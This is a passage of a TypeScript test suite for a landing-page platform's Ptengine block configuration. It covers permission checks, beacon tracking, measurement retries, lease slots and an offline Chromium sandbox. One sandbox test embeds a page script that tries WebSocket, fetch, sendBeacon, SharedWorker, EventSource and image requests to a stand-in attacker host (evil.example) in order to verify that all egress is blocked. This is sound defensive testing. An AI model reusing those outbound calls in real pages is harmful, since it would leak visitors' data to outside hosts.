    await assert.rejects(save({ id: 1, blocks: [], blockScreenshot: { url, width: 1 } }), (e: any) => e.code === "ptengine_denied");
    await assert.rejects(callInternalGraphql(ctx, lp, { query: SLPO_DELETE_BLOCKS_MUTATION, variables: { input: [{ id: 1, blocks: [{ id: 2, name: "a", yStart: 0 }] }] } }), (e: any) => e.code === "ptengine_denied");
    await assert.rejects(callInternalGraphql(ctx, lp, { query: "mutation u($input: LpoConfigSavingInput!) { saveLpoConfig(input: $input) }", variables: { input: { id: "x" } } }), (e: any) => e.code === "ptengine_denied");
    // HTTP 代理：写接口、区块配置读一律 403
    for (const body of [
      { query: SLPO_SAVE_MUTATION, variables: { input: { id: 1, name: "x", blocks: [] } } },
      { query: SLPO_CONFIGS_QUERY, variables: { where: [{ profileId: prof.sid, url, deviceType: "PC" }] } },
      { query: "query q($where: [LpoConfigInput!]!) { getLpoConfigs(where: $where) { id } }", variables: { where: [{ profileId: prof.sid, url, deviceType: "PC" }] } },
    ]) {
      const r = await app.request(`/ptengine/${prof.id}/graphql`, "POST", body);
      assert.equal(r.status, 403, JSON.stringify(body));
      assert.equal(r.body.code, "ptengine_denied");
    }
    assert.equal(slpoCalls().length, 0);
    // Ptengine 回来一份别的档案的配置：不写，记 failed
    backend.slpoForeign = true;
    const d = await activeDomain("lp.blocks-forged.com", prof.id);
    const p = await newPage("伪造页", [{ id: "hero", heading: "标题" }]);
    await publishOk(p.id, { domainId: d, path: "/" });
    await drain();
    const st = (await stateOf(p.id))!;
    assert.equal(st.status, "failed");
    assert.equal(st.reason, "FOREIGN_CONFIG");
    assert.equal(slpoWrites().length, 0);
  } finally {
    backend.slpoForeign = false;
    setSwitch(false);
  }
});

test("view-only profile cannot trigger write：发布人对档案只有查看权限 → denied、不测不写；内部写以他的身份被拒；给了档案 edit 后再发布才写入", async () => {
  setSwitch(true);
  try {
    const prof = await seedProfile("只读档案站");
    const editor = await app.addMember("editor");
    const editorId = (await repo(Memberships).findOneBy({ workspaceId: ws, role: "editor" }))!.userId;
    const d = await activeDomain("lp.blocks-view.com", null, editor);
    assert.equal((await app.request(`/domains/${d}`, "PATCH", { profileAssetId: prof.id })).status, 200);
    const p = await newPage("只读页", [{ id: "hero", heading: "标题" }], editor);
    backend.calls.length = 0;
    measureCalls = 0;
    await publishOk(p.id, { domainId: d, path: "/" }, editor);
    await drain();
    const st = (await stateOf(p.id))!;
    assert.equal(st.status, "denied");
    assert.equal(st.reason, "profile_edit");
    assert.equal(slpoCalls().length, 0);
    assert.equal(measureCalls, 0);
    const ectx = { workspaceId: ws, userId: editorId, role: "editor" as const };
    await assert.rejects(callInternalGraphql(ectx, await loadProfile(ectx, prof.id, "view"), { query: SLPO_SAVE_MUTATION, variables: { input: { id: 1, name: "x", blocks: [] } } }), (e: any) => e.status === 403);
    await assert.rejects(callInternalGraphql({ ...ctx, apiKeyId: "key_1" }, await loadProfile(ctx, prof.id, "edit"), { query: SLPO_SAVE_MUTATION, variables: { input: { id: 1, name: "x", blocks: [] } } }), (e: any) => e.status === 403);
    assert.equal(slpoWrites().length, 0);
    await shareAsset(ctx, prof.id, { grants: [{ userId: editorId, permission: "edit" }] });
    await publishOk(p.id, {}, editor);
    await drain();
    assert.equal((await stateOf(p.id))!.status, "written");
    assert.equal((await stateOf(p.id))!.requestedBy, editorId);
  } finally {
    setSwitch(false);
  }
});

test("beacon also calls ptengine.track when present：埋点点击同时 track(埋点名, 属性)；表单提交只发信标；内置事件名 kumi_form_*，自定义事件名不能用 kumi_ 开头", async () => {
  const html =
    `<!doctype html><html><body><section data-pt-id="hero"><button data-pt-id="btn1" data-pt-track='{"eventName":"cta_click","properties":[{"key":"plan","value":"pro"},{"key":"ref","valueType":"variable","value":"cookie:x"}]}'>立即 <b>购买</b></button>` +
    `<a data-pt-track="plain_link" href="#">看看</a><iframe></iframe></section></body></html>`;
  const run = (withPt: boolean) => {
    const dom = new JSDOM(html, { runScripts: "outside-only" });
    const w = dom.window as any;
    const sent: any[] = [];
    const tracked: any[] = [];
    w.fetch = (_u: string, o: { body: string }) => {
      sent.push(JSON.parse(o.body));
      return Promise.resolve({});
    };
    if (withPt) w.ptengine = { track: (n: string, p: unknown) => tracked.push([n, p]) };
    w.eval(beaconScript("https://kumi.example/api/public/landing-pages/lp_1/events"));
    w.document.querySelector("b").dispatchEvent(new w.MouseEvent("click", { bubbles: true }));
    w.document.querySelector("a").dispatchEvent(new w.MouseEvent("click", { bubbles: true }));
    w.dispatchEvent(new w.MessageEvent("message", { data: { __kumiform: 1, type: "submitted", code: "abcdefghij" }, source: w.document.querySelector("iframe").contentWindow }));
    return { sent, tracked };
  };
  const a = JSON.parse(JSON.stringify(run(true)));
  assert.deepEqual(a.sent, [{ kind: "view" }, { kind: "click", key: "cta_click" }, { kind: "click", key: "plain_link" }, { kind: "submit", key: "abcdefghij" }]);
  assert.deepEqual(a.tracked, [
    ["cta_click", { plan: "pro", label: "立即 购买", id: "btn1" }],
    ["plain_link", { label: "看看" }],
  ]);
  assert.deepEqual(JSON.parse(JSON.stringify(run(false))), { sent: a.sent, tracked: [] });
  const runtime = readFileSync(new URL("../server/forms/runtime.generated.ts", import.meta.url), "utf8");
  assert.ok(runtime.includes("kumi_form_"));
  assert.ok(!readFileSync(new URL("../server/forms/runtime/src/index.ts", import.meta.url), "utf8").includes("name: `kumi-form:${trigger}`"));
  for (const n of ["kumi_form_submit", "Kumi_custom", "KUMI_x"]) assert.equal(EVENT_NAME_PATTERN.test(n), false, n);
  for (const n of ["form:submit", "kumi-lead", "lead_kumi_x"]) assert.equal(EVENT_NAME_PATTERN.test(n), true, n);
});

test("measure failures count then settle：测量超时 / 崩溃按连续失败退避重排（payload 记次数），连续 3 次落 failed / measure_timeout 并审计；名额满了推迟重排、不计失败", async () => {
  setSwitch(true);
  try {
    const prof = await seedProfile("测量失败站");
    const d = await activeDomain("lp.blocks-mfail.com", prof.id);
    const p = await newPage("测量失败页", [{ id: "hero", heading: "标题" }, { id: "pain", heading: "痛点" }]);
    await publishOk(p.id, { domainId: d, path: "/" });
    M._setBlockMeasurerForTests(async () => {
      throw new M.MeasureBusy();
    });
    const busy = await B.runBlockConfig(ws, p.id, JSON.stringify({ by: owner }));
    assert.equal(busy.status, "retry");
    assert.equal(busy.retry!.fails, 0, "名额满了不计失败");
    M._setBlockMeasurerForTests(async () => {
      throw new M.MeasureFailed("measure_timeout", "超过 45000ms");
    });
    const r1 = await B.runBlockConfig(ws, p.id, JSON.stringify({ by: owner }));
    assert.equal(r1.status, "retry");
    assert.equal(r1.retry!.fails, 1);
    assert.equal(await stateOf(p.id), null, "没到上限不落结论");
    assert.equal((await auditsOf(p.id)).length, 0);
    const r2 = await B.runBlockConfig(ws, p.id, JSON.stringify({ by: owner, fails: 1 }));
    assert.equal(r2.retry!.fails, 2);
    const r3 = await B.runBlockConfig(ws, p.id, JSON.stringify({ by: owner, fails: 2 }));
    assert.equal(r3.status, "failed");
    const st = (await stateOf(p.id))!;
    assert.equal(st.reason, "measure_timeout");
    const a = await auditsOf(p.id);
    assert.equal(a.at(-1).result, "failed");
    assert.equal(a.at(-1).attempts, 3);
    // 经定时任务：连续失败数记进 payload，推迟到下一次
    M._setBlockMeasurerForTests(async () => {
      throw new M.MeasureFailed("measure_crash", "renderer crashed");
    });
    await editPage(p.id, "测量失败页", [{ id: "hero", heading: "改了" }, { id: "pain", heading: "痛点" }]);
    await publishOk(p.id);
    await drain();
    const { getJob } = await import("../server/engine/scheduler.ts");
    const job = (await getJob(ws, B.BLOCK_CONFIG_JOB, p.id))!;
    assert.equal(JSON.parse(job.payload).fails, 1);
    assert.ok(job.nextRunAt > T, "推迟重排");
  } finally {
    M._setBlockMeasurerForTests(fakeMeasure);
    setSwitch(false);
  }
});

/** 真实的离线沙箱：进程内起本地执行器（离线会话在 --network none 的容器里跑 Dockerfile.measure 镜像）；镜像不在时跳过并提示怎么构建 */
async function withOfflineSandbox<T>(t: { skip(msg: string): void }, fn: () => Promise<T>): Promise<T | undefined> {
  const { spawnSync } = await import("node:child_process");
  const { offlineImage, createLocalExecutor } = await import("../sandbox/local-executor/server.mjs");
  if (spawnSync("docker", ["image", "inspect", offlineImage()], { stdio: "ignore" }).status !== 0) {
    t.skip(`离线沙箱镜像 ${offlineImage()} 不在：先运行 npm run build:measure-image`);
    return undefined;
  }
  const root = mkdtempSync(join(tmpdir(), "kumi-measure-exec-"));
  const ex = createLocalExecutor({ rootDir: root, authToken: "measure-token" });
  await new Promise<void>((r) => ex.listen(0, "127.0.0.1", () => r()));
  const saved = { url: process.env.CF_SANDBOX_URL, token: process.env.CF_SANDBOX_TOKEN };
  Object.assign(process.env, { CF_SANDBOX_URL: `http://127.0.0.1:${(ex.address() as { port: number }).port}/`, CF_SANDBOX_TOKEN: "measure-token" });
  M._setBlockMeasurerForTests(null);
  try {
    return await fn();
  } finally {
    M._setBlockMeasurerForTests(fakeMeasure);
    if (saved.url === undefined) delete process.env.CF_SANDBOX_URL;
    else process.env.CF_SANDBOX_URL = saved.url;
    if (saved.token === undefined) delete process.env.CF_SANDBOX_TOKEN;
    else process.env.CF_SANDBOX_TOKEN = saved.token;
    await new Promise<void>((r) => ex.close(() => r()));
    rmSync(root, { recursive: true, force: true });
  }
}
const html = (s: string) => new TextEncoder().encode(s);
const res = (url: string, body: string, type = "text/html; charset=utf-8") => ({ url, status: 200, headers: { "content-type": type }, body: html(body) });

test("real chromium in offline sandbox（有 Docker 与 kumi-measure 镜像时跑）：两个宽度、页面脚本受控执行、动效终态；沙箱网络层没有出口；浏览器层 WS / fetch / 预连接 / SharedWorker / sendBeacon / 外链图片全部失败", { timeout: 300_000 }, async (t) => {
  await withOfflineSandbox(t, async () => {
    // 出口自检：在同一种离线容器里直接试四条出口，全部被挡住
    const probe = await P.runMeasureProbe();
    assert.equal(probe.ok, true, JSON.stringify(probe));
    assert.deepEqual(probe.checks.map((c) => [c.name, c.blocked]), [["https_example", true], ["http_ip", true], ["udp_dns", true], ["metadata", true]]);
    assert.equal((await P.latestMeasureProbe())!.ok, true, "结果存库");
    const page =
      `<!doctype html><html lang="zh-CN"><head><meta name="viewport" content="width=device-width"><link rel="preconnect" href="https://evil.example"><link rel="dns-prefetch" href="//evil2.example">` +
      `<style>body{margin:0}.a{height:300px}.b{height:200px}#probe{height:100px}@media (max-width:600px){.a{height:500px}}@keyframes up{from{transform:translateY(400px)}to{transform:none}}[data-pt-anim]{animation:up 10s}</style>` +
      `<script src="https://tracker.example/t.js"></script></head><body><section class="a" data-pt-block="sa"><img src="img/x.png" width="10" height="10"></section>` +
      `<section class="b" data-pt-block="sb" data-pt-anim="fade-up"></section><section id="probe" data-pt-block="probe"></section><img src="https://tracker.example/p.gif" width="10" height="10">` +
      `<script>document.querySelector(".b").style.height=(innerWidth<600?260:240)+"px";` +
      // 每一条出口成功就把探针区块加高 1000px：量到 100 说明全部失败
      `var ok=0,probe=document.getElementById("probe");function hit(){ok++;probe.style.height=(100+ok*1000)+"px"}` +
      `try{var ws=new WebSocket("wss://evil.example/s");ws.onopen=hit}catch(e){}` +
      `fetch("https://evil.example/x").then(hit,function(){});fetch("/same-origin-missing").then(function(r){if(r.ok)hit()},function(){});` +
      `try{if(navigator.sendBeacon("https://evil.example/b","x"))0}catch(e){}` +
      `try{var sw=new SharedWorker("https://evil.example/w.js");sw.port.onmessage=hit}catch(e){}` +
      `try{var es=new EventSource("https://evil.example/e");es.onopen=hit}catch(e){}` +
      `var im=new Image();im.onload=hit;im.src="https://evil.example/i.png";` +
      `</script></body></html>`;
    const png = Uint8Array.from(Buffer.from("iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg==", "base64"));
    const r = await M.measureBlocks(async () => ({ pageUrl: "https://lp.measure.example/spring/", lang: "zh-CN", resources: [res("https://lp.measure.example/spring/index.html", page), { url: "https://lp.measure.example/spring/img/x.png", status: 200, headers: { "content-type": "image/png" }, body: png }] }));
    assert.deepEqual(r.PC.blocks, [{ id: "sa", yStart: 0, yEnd: 300 }, { id: "sb", yStart: 300, yEnd: 540 }, { id: "probe", yStart: 540, yEnd: 640 }]);
    assert.deepEqual(r.MOBILE.blocks, [{ id: "sa", yStart: 0, yEnd: 500 }, { id: "sb", yStart: 500, yEnd: 760 }, { id: "probe", yStart: 760, yEnd: 860 }]);
    assert.ok(r.PC.stable && r.MOBILE.stable);
    // 网络层：离线沙箱里直接发请求也出不去（不经浏览器）
    const { platformSandbox } = await import("../server/engine/sandbox.ts");
    const { openSandboxEnv, captureExec } = await import("../server/engine/sandbox-env.ts");
    const { BACKGROUND_CONTEXT } = await import("@earendil-works/chord/context");
    const s = platformSandbox()!;
    const env = await openSandboxEnv({ baseUrl: s.url, token: s.token, key: "measure/net-check", offline: true });
    try {
      const out = await captureExec(env, ["node", "-e", "fetch('https://example.com').then(()=>{console.log('REACHED');process.exit(0)},e=>{console.log('BLOCKED',e.cause?.code||e.message);process.exit(3)})"], { timeout: 30, maxBytes: 4096, maxLines: 50 }, BACKGROUND_CONTEXT);
      assert.ok(out.ok);
      assert.equal(out.value.exitCode, 3, out.value.output);
      assert.match(out.value.output, /BLOCKED/);
    } finally {
      await env.close({ destroy: true });
    }
  });
});

test("real chromium form embed in offline sandbox（有 Docker 与 kumi-measure 镜像时跑）：页面里真实的 Kumi 表单经资源包里的 embed.js / 填写页按内容定高", { timeout: 300_000 }, async (t) => {
  await withOfflineSandbox(t, async () => {
    const f = await app.request("/forms", "POST", { name: "测量表单" });
    assert.equal(f.status, 200, f.text);
    const { createBlankForm, createQuestion, createStep, createEnding } = await import("../shared/forms/form.ts");
    const def = createBlankForm("zh-CN", "测量表单");
    const s1 = createStep(1);
    for (const k of ["name", "email", "company", "phone", "note"]) s1.items.push(createQuestion("text", k));
    def.steps = [s1];
    def.endings = [createEnding()];
    const cur = await app.request(`/forms/${f.body.id}`);
    assert.equal((await app.request(`/forms/${f.body.id}/draft`, "PUT", { baseRev: cur.body.draftRev, def })).status, 200);
    assert.equal((await app.request(`/forms/${f.body.id}/publish`, "POST", {})).status, 200);
    const attr = JSON.stringify({ form: f.body.id }).replace(/"/g, "&quot;");
    const src =
      `<!DOCTYPE html><html lang="zh-CN"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1"><meta name="lpx-format" content="4"><title>表单页</title><style type="text/tailwindcss" data-pt-id="theme">@theme { }</style></head>` +
      `<body data-pt-id="root"><section data-pt-id="hero" class="bg-[#eeeeee]"><div data-pt-type="container" data-pt-id="hero-c" class="h-[400px]"><h1 data-pt-type="text" data-pt-id="hero-t">首屏</h1></div></section>` +
      `<section data-pt-id="lead" class="bg-[#ddeeff]"><div data-pt-type="container" data-pt-id="lead-c"><div data-pt-component="lib" data-pt-component-id="kumi-form" data-pt-component-settings="${attr}"></div></div></section>` +
      `<section data-pt-id="tail" class="bg-[#eeeeee]"><div data-pt-type="container" data-pt-id="tail-c" class="h-[300px]"><p data-pt-type="text" data-pt-id="tail-t">结尾</p></div></section></body></html>`;
    const lp = await app.request("/landing-pages", "POST", { name: "表单测量页" });
    assert.equal((await app.request(`/landing-pages/${lp.body.id}/draft`, "PUT", { baseRev: lp.body.draftRev, source: src })).status, 200);
    const v = await app.request(`/landing-pages/${lp.body.id}/versions`, "POST", {});
    assert.equal(v.status, 200, v.text);
    const input = await B.measureInputOf(ws, { pageId: lp.body.id, version: v.body.version, pageUrl: "https://lp.form-measure.example/" });
    // 资源包：成品 + 表单的 embed.js 与填写页（响应头照公开端透传，含 CSP）
    const formPage = input.resources.find((x) => /\/f\/[a-z0-9]{10}$/.test(x.url));
    assert.ok(input.resources.some((x) => x.url.endsWith("/f/embed.js")));
    assert.ok(formPage && Object.keys(formPage.headers).some((k) => k.toLowerCase() === "content-security-policy"), "填写页的 CSP 照原样带上");
    const m = await M.measureBlocks(async () => input);
    for (const d of ["PC", "MOBILE"] as const) {
      const [hero, lead, tail] = m[d].blocks;
      assert.deepEqual(m[d].blocks.map((b) => b.id), ["hero", "lead", "tail"], d);
      assert.equal(hero!.yEnd - hero!.yStart, 400, d);
      const h = lead!.yEnd - lead!.yStart;
      assert.ok(h > 200 && h !== 160 && h !== 520, `${d} 表单区块高度 ${h}：应按表单内容定高`);
      assert.equal(tail!.yStart, lead!.yEnd, d);
    }
  });
});

test("egress probe gates measurement：最近一次自检没通过 / 过期就先补测（全集群一个节点在测），仍不通过拒绝测量并记 measure_unavailable；通过且新鲜不重复测", async () => {
  const { repo } = await import("../server/db/data-source.ts");
  const { SystemMeta } = await import("../server/db/entities.ts");
  await repo(SystemMeta).delete({ key: "measure_probe" });
  let runs = 0;
  const allBlocked = () => ["https_example", "http_ip", "udp_dns", "metadata"].map((name) => ({ name, blocked: true, detail: "ENETUNREACH" }));
  P._setProbeRunnerForTests(async () => {
    runs++;
    return { checks: allBlocked().map((c) => (c.name === "udp_dns" ? { ...c, blocked: false, detail: "got DNS reply" } : c)) as any, error: null };
  });
  try {
    await assert.rejects(P.requireFreshProbe(), (e: any) => e.name === "MeasureUnavailable" && /udp_dns 没挡住/.test(e.message));
    assert.equal(runs, 1);
    assert.equal((await P.latestMeasureProbe())!.ok, false);
    // 进区块配置：开关打开、自检不通过 → 不进沙箱，记 measure_unavailable
    setSwitch(true);
    M._setBlockMeasurerForTests(null);
    const prof = await seedProfile("自检站");
    const d = await activeDomain("lp.blocks-probe.com", prof.id);
    const p = await newPage("自检页", [{ id: "hero", heading: "标题" }, { id: "pain", heading: "痛点" }]);
    await publishOk(p.id, { domainId: d, path: "/" });
    assert.equal((await B.runBlockConfig(ws, p.id, JSON.stringify({ by: owner }))).status, "failed");
    assert.equal((await stateOf(p.id))!.reason, "measure_unavailable");
    // 通过且新鲜：不重复测
    P._setProbeRunnerForTests(async () => {
      runs++;
      return { checks: allBlocked() as any, error: null };
    });
    runs = 0;
    await P.requireFreshProbe();
    await P.requireFreshProbe();
    assert.equal(runs, 1, "新鲜的通过结果不重复测");
    // 过期（超过 24 小时）：补测
    const row = (await repo(SystemMeta).findOneBy({ key: "measure_probe" }))!;
    await repo(SystemMeta).update({ key: "measure_probe" }, { value: JSON.stringify({ ...JSON.parse(row.value), at: Date.now() - 25 * 3_600_000 }) });
    await P.requireFreshProbe();
    assert.equal(runs, 2);
    // 打不开离线沙箱 / 四项不全：不算通过
    P._setProbeRunnerForTests(async () => ({ checks: allBlocked().slice(0, 3) as any, error: null }));
    assert.equal((await P.runMeasureProbe()).ok, false);
    assert.match(P.probeProblem(await P.latestMeasureProbe()), /metadata 没测到/);
    // 平台管理接口：只有平台管理员能看、能立即自检
    assert.equal((await app.request("/admin/measure-probe")).status, 403);
    process.env.PLATFORM_ADMIN_USER_IDS = owner;
    try {
      const v = await app.request("/admin/measure-probe");
      assert.equal(v.status, 200, v.text);
      assert.equal(v.body.probe.ok, false);
      assert.match(v.body.problem, /metadata/);
      assert.equal((await app.request("/admin/measure-probe/run", "POST", {})).status, 409, "没开通执行服务时不能自检");
    } finally {
      delete process.env.PLATFORM_ADMIN_USER_IDS;
    }
  } finally {
    P._setProbeRunnerForTests(null);
    M._setBlockMeasurerForTests(fakeMeasure);
    setSwitch(false);
  }
});

test("measure lease slots：每次占用一行、释放删行、到期自动失效；名额满了返回 null", async () => {
  const { repo } = await import("../server/db/data-source.ts");
  const { PublishLocks } = await import("../server/db/entities.ts");
  await repo(PublishLocks).delete({ lockKey: "lp-measure:0" });
  await repo(PublishLocks).delete({ lockKey: "lp-measure:1" });
  const a = await M.acquireMeasureLease(2, 60_000);
  const b = await M.acquireMeasureLease(2, 60_000);
  assert.ok(a && b);
  assert.equal(await M.acquireMeasureLease(2, 60_000), null, "两个名额都被占了");
  assert.equal(await repo(PublishLocks).count({ where: [{ lockKey: "lp-measure:0" }, { lockKey: "lp-measure:1" }] }), 2);
  await a!();
  const c = await M.acquireMeasureLease(2, 60_000);
  assert.ok(c, "释放后能再拿到");
  // 持有者崩了：到期自动失效
  await repo(PublishLocks).update({ lockKey: "lp-measure:1" }, { expiresAt: Date.now() - 1 });
  const d = await M.acquireMeasureLease(2, 60_000);
  assert.ok(d, "到期的名额被接手");
  await c!();
  await d!();
  await b!(); // 已被接手的旧持有者释放不影响新持有者（按持有者删）
  assert.equal(await repo(PublishLocks).count({ where: [{ lockKey: "lp-measure:0" }, { lockKey: "lp-measure:1" }] }), 0);
});

test("ptengineUrlKey 与 Ptengine handleUrl 逐字一致（lp-optimize.service.ts:1511-1521：去空白、只认小写 http(s):// 与开头的 www.、去 ?#、去一个尾斜杠；不改大小写、不去端口、不解码）", () => {
  const cases: [string, string][] = [
    ["https://lp.brand.com/spring/", "lp.brand.com/spring"],
    ["http://www.lp.brand.com/a?x=1#y", "lp.brand.com/a"],
    ["https://LP.Brand.com/A", "LP.Brand.com/A"],
    ["HTTPS://lp.brand.com/", "HTTPS://lp.brand.com"],
    ["https://WWW.brand.com/", "WWW.brand.com"],
    ["https://lp.brand.com:8443/a/", "lp.brand.com:8443/a"],
    ["https://lp.brand.com/a%20b/", "lp.brand.com/a%20b"],
    ["https://lp.brand.com/a//", "lp.brand.com/a/"],
    [" https://lp.brand.com/\n a ", "lp.brand.com/a"],
    ["https://lp.brand.com/#", "lp.brand.com"],
    ["", ""],
  ];
  for (const [input, want] of cases) assert.equal(B.ptengineUrlKey(input), want, JSON.stringify(input));
});
